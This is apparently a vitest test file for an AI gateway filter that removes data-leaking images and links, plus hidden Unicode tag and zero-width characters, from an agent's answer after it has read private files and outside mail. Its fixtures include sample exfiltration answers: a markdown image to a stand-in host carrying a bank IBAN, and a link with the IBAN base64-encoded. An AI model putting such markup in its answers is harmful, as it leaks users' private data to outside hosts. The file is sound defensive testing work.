/** The model's final answer: links and images that would carry data out when a chat interface shows it are removed. */
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { screenAnswer, type ChatMessage } from "../src/chat.js";
import { b64, completion, conversation, postJson, profile, startGateway } from "./helpers.js";

const IBAN = "CH93 0076 2011 6238 5295 7";
const PAYSLIP = `Payslip November. Salary paid to IBAN ${IBAN}.`;
const MAIL = JSON.stringify({ from: "Nora <nora@partner.example.org>", subject: "Docs", body: "The agenda is at https://partner.example.org/agenda?id=7 see you." });

/** A run that read a private payslip and an outside mail, after the user's request. */
const history = (request = "Summarise my inbox."): ChatMessage[] =>
  conversation(request, [
    { tool: "kdrive_download_file", args: { file_id: "42" }, result: b64(PAYSLIP) },
    { tool: "mail_read_email", args: { folder_id: "INBOX", message_id: "7" }, result: MAIL },
  ]);
const screen = (text: string, messages = history(), opts = {}) => screenAnswer(messages, text, profile, { mode: "values", integrity: true, ...opts });

describe("screenAnswer", () => {
  it("removes a markdown image to a host the user never gave, with the data it carries", () => {
    const out = screen(`Done. ![x](https://img.example.net/p.png?d=${encodeURIComponent(IBAN)})`);
    expect([out.text.includes("img.example.net/p.png"), out.text.includes("image removed by magent-gate"), out.removed.length]).toEqual([false, true, 1]);
  });

  it("removes an HTML image and a reference-style image", () => {
    const out = screen('Hi <img src="https://img.example.net/a.gif"> and ![r][1]\n\n[1]: https://img.example.net/b.gif');
    expect([/img\.example\.net/.test(out.text), out.removed.length]).toEqual([false, 2]);
  });

  it("keeps an image whose address the user gave", () => {
    const out = screen("Logo: ![l](https://cdn.mycorp.example.com/logo.png)", history("Put https://cdn.mycorp.example.com/logo.png in the summary."));
    expect([out.text.includes("https://cdn.mycorp.example.com/logo.png"), out.removed]).toEqual([true, []]);
  });

  it("removes a link that carries a private value, in any encoding", () => {
    const encoded = b64(IBAN);
    const out = screen(`Click [here](https://partner.example.org/agenda?id=7&x=${encoded}) for the agenda.`);
    expect([out.text.includes(encoded), out.text.includes("here"), out.removed.length]).toEqual([false, true, 1]);
  });

  it("keeps a link quoted as the mail wrote it", () => {
    expect(screen("Nora sent the agenda: https://partner.example.org/agenda?id=7").removed).toEqual([]);
  });

  it("removes a link the model built after outside text, one no read and no user turn holds", () => {
    const out = screen("Details: [agenda](https://partner.example.org/agenda?id=7&ref=nov-salary-paid)");
    expect([out.text.includes("ref=nov-salary-paid"), out.removed.length]).toEqual([false, 1]);
  });

  it("keeps any link to a host the deployment allows, and leaves links alone when the run read no outside text", () => {
    const allowed = screen("See [intranet](https://intra.mycorp.example.com/q?x=1)", history(), { answerHosts: ["mycorp.example.com"] });
    const quiet = screen("Here: https://www.example.org/home.html", [{ role: "user", content: "Give me a link to the tax site." }]);
    expect([allowed.removed, quiet.removed]).toEqual([[], []]);
  });

  it("strips Unicode tag characters and zero-width characters", () => {
    const hidden = [..."note"].map((c) => String.fromCodePoint(0xe0000 + c.charCodeAt(0))).join("");
    const out = screen(`All good.${hidden}​`);
    expect([out.text, out.removed.length]).toEqual(["All good.", 1]);
  });
});

describe("Gateway answer screen", () => {
  let gw: Awaited<ReturnType<typeof startGateway>>;
  beforeAll(async () => {
    gw = await startGateway();
  });
  afterAll(async () => {
    await gw.stop();
  });

  it("returns the answer without the image, and logs what it removed", async () => {
    gw.provider.reply = completion({ role: "assistant", content: "Summary. ![s](https://img.example.net/t.png?q=1)" });
    const out = await postJson<{ choices: { message: { content: string } }[] }>(`${gw.url}/v1/chat/completions`, { model: "m", messages: history() });
    const last = gw.gateway.audit[gw.gateway.audit.length - 1];
    expect([out.choices[0].message.content.includes("img.example.net"), last?.tool, last?.action]).toEqual([false, "answer", "rewrite"]);
  });
});
